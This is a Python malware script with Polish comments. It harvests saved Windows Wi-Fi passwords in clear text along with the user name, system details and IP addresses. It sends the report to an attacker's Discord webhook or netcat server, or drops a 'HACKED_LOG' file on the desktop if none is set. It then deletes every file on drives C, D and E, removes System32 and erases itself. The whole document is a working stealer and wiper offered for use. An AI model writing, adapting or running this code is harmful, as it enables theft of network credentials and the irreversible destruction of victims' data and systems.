import os
import sys
import socket
import subprocess
import requests
import shutil
import platform
import time
from datetime import datetime

# KONFIGURACJA — PODAJ SWÓJ LINK (MOŻE UŻYĆ WEBHOOKA DISCORD LUB SERWERA NETCAT)
WEBHOOK_URL = "TUTAJ_WKLEJ_SWÓJ_URL" 

def get_public_ip():
    try:
        return requests.get('https://api.ipify.org').text
    except:
        return "Unknown"

def get_local_ip():
    try:
        s = socket.socket(socket.socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except:
        return "Unknown"

def steal_wifi_passwords():
    data = []
    try:
        # Komenda dla Windowsa do wylistowania profili
        profiles = subprocess.check_output('netsh wlan show profiles', shell=True).decode('utf-8', errors="ignore").split('\n')
        profiles = [line.split(':')[1].strip() for line in profiles if "All User Profile" in line]

        for profile in profiles:
            try:
                # Pobranie hasła dla konkretnego profilu w postaci czystego tekstu
                password_info = subprocess.check_output(f'netsh wlan show profile name="{profile}" key=clear', shell=True).decode('utf-8', errors="ignore")
                
                # Parsowanie hasła
                password_lines = [line.strip() for line in password_info.split('\n') if "Key Content" in line]
                password = password_lines[0].split(':')[1].strip() if password_lines else "NO_PASSWORD"
                data.append(f"SSID: {profile} | PASS: {password}")
            except Exception:
                data.append(f"SSID: {profile} | PASS: ERROR_READING")
    except Exception as e:
        data.append(f"WIFI_SCAN_ERROR: {e}")
    
    return "\n".join(data)

def send_report(ip_pub, ip_loc, wifi):
    message = f"""
    --- ZAINFEKOWANY SYSTEM ---
    Czas: {datetime.now()}
    System: {platform.system()} {platform.release()}
    Użytkownik: {os.getlogin()}
    Public IP: {ip_pub}
    Local IP: {ip_loc}
    --- HASŁA WIFI ---
    {wifi}
    -------------------------
    """
    
    # Jeśli nie skonfigurowałeś Webhooka, zapisz lokalnie na pulpicie jako "proof.txt" przed usunięciem
    try:
        if WEBHOOK_URL != "TUTAJ_WKLEJ_SWÓJ_URL":
            requests.post(WEBHOOK_URL, json={"content": message})
        else:
            # Fallback - zapisz na pulpicie, bo nie mamy gdzie wysłać
            desktop = os.path.join(os.path.join(os.environ['USERPROFILE']), 'Desktop') 
            with open(os.path.join(desktop, 'HACKED_LOG.txt'), 'w') as f:
                f.write(message)
    except Exception:
        pass

def total_wipe():
    # Cel: dyski C, D, E oraz Shadow Copies (przywracanie systemu)
    drives = ['C:\\', 'D:\\', 'E:\\']
    
    for drive in drives:
        if os.path.exists(drive):
            for root, dirs, files in os.walk(drive):
                for file in files:
                    try:
                        file_path = os.path.join(root, file)
                        # Usuń plik natychmiastowo (irrecoverable bez softu do odzyskiwania)
                        os.remove(file_path)
                    except Exception:
                        continue
        
        # Dodatkowy cios: usunięcie Windows Registry i System32 jeśli możliwe (wprowadzi BSOD)
        try:
            system32 = os.path.join(drive, "Windows\\System32")
            if os.path.exists(system32):
                shutil.rmtree(system32, ignore_errors=True)
        except:
            pass

def main():
    # KROK 1: Zgromadź dane
    pub_ip = get_public_ip()
    loc_ip = get_local_ip()
    wifi_data = steal_wifi_passwords()
    
    # KROK 2: Wyślij raport (spam/steal)
    send_report(pub_ip, loc_ip, wifi_data)
    
    # KROK 3: Zniszcz system (po krótkim oczekiwaniu)
    time.sleep(2)
    total_wipe()
    
    # Czysta karta (opcjonalne usunięcie samego skryptu po wykonaniu)
    try:
        os.remove(sys.argv[0])
    except:
        pass

if __name__ == "__main__":
    main()